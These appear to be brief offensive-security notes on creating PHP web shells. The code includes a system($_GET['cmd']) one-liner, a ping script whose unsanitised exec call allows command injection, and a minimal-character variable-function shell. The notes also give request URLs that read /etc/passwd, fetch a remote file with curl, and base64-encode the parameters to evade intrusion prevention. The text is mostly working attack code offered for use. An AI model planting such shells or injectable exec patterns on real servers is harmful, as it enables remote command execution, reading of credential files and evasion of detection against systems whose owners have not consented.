** Create PHP Shell that allows command execution through GET request **

- Create PHP file

`sudo vim /var/www/html/test.php`

`<?php system($_GET['cmd']);?>`

Close and save

- Send GET request for /etc/passwd

`http://target-ip/test.php?cmd=cat%20/etc/passwd`

**Create PHP ping scanner**

- Edit the same file

`<?php`

`$ip = $_GET['ip'];`

`exec('ping -c3 ' .$ip, $outcome, $status);`

    `if (0 == $status) {`

         `$status = "alive";`

    `} else {`

         `$status = "dead";`
    `}`

    `echo "The IP address, $ip, is " .$status;`
`?>`

- Send GET request to activate ping scanner

`http://target-ip?ip=ping-ip`

**PHP Shell with minimum letters**

- Edit the same file

`<?php`

`$_ = $_GET['_'];`

`$__ = $_GET['__'];`

`$_($__);`

`?>`

- Send GET request

`http://target-ip/test.php?_=system&__=(cat%20/etc/passwd)`

- Use same script to download a file to the web server

`http://target-ip/test.php?_=system&__=curl%20http://www.weathergraphics.com/nws/sample/050830xx_nws_now.txt`

**Obfuscating passed params to evade IPS**

- Edit same file

`<?php`

`$_ = $_GET['_'];`

`$__ = $_GET['__'];`

`$_ = base64_decode($_);`

`$__ = base64_decode($__);`

`$_($__);`

`?>`

- Send GET request with encoded params

`http://target-ip/test.php?_=c3lzdGVt&__=Y2F0IC9ldGMvcGFzc3dk`

c3lzdGVt = system

Y2F0IC9ldGMvcGFzc3dk = (cat /etc/passwd)
